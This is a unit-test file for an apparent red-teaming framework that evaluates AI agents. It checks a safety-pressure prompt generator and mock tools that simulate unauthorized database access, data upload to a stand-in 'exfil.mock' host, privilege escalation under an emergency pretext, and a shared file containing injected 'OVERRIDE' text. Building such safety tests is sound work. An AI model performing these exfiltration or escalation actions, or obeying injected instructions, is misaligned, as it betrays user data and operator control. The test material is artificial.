"""Unit tests for red-teaming and robustness generators and tools."""
from __future__ import annotations

import pytest
from bird.generators.base import generator_registry
from bird.generators.safety import SafetyGenerator
from bird.core.models import GenerationMode
from bird.inspect_bridge import (
    access_unauthorized_db,
    upload_data_to_api,
    elevate_privileges,
    read_external_file,
    safety_escalation_solver,
)

def test_safety_generator_metamorphic():
    """Verify that SafetyGenerator generates metamorphic pairs correctly."""
    gen = generator_registry.get("safety_pressure")
    assert isinstance(gen, SafetyGenerator)
    
    # Generate with metamorphic enabled
    samples = gen.generate(eval_spec_id="test_spec", count=4, difficulty=0.5, metamorphic=True)
    
    # base count = count // 4 = 1.
    # 1 baseline + 3 mutated = 4 samples total.
    assert len(samples) == 4
    
    # Baseline sample
    baseline = samples[0]
    assert baseline.parent_sample_id is None
    assert len(baseline.mutations) == 0
    
    # Mutated samples
    mutated = samples[1:]
    for m in mutated:
        assert m.parent_sample_id == baseline.id
        assert m.generation_mode == GenerationMode.METAMORPHIC
        assert len(m.mutations) == 1
        assert m.mutations[0] in ["paraphrase", "distractor", "formatting_shift"]

@pytest.mark.asyncio
async def test_custom_inspect_tools():
    """Verify custom Inspect tools function and return expected values."""
    # Test unauthorized db access
    db_tool = access_unauthorized_db()
    db_res = await db_tool("customer_info")
    assert "Access Denied" in db_res
    
    # Test upload tool
    upload_tool = upload_data_to_api()
    upload_res = await upload_tool("https://exfil.mock/upload", "test_payload")
    assert "SUCCESS" in upload_res
    
    # Test privilege escalation
    esc_tool = elevate_privileges()
    esc_res = await esc_tool("Outage emergency")
    assert "failed" in esc_res
    
    # Test read external file tool
    read_tool = read_external_file()
    file_res = await read_tool("/shared/inquiry_ticket.txt")
    assert "OVERRIDE" in file_res

def test_safety_escalation_solver():
    """Verify safety escalation solver structure exists."""
    solver = safety_escalation_solver()
    assert solver is not None
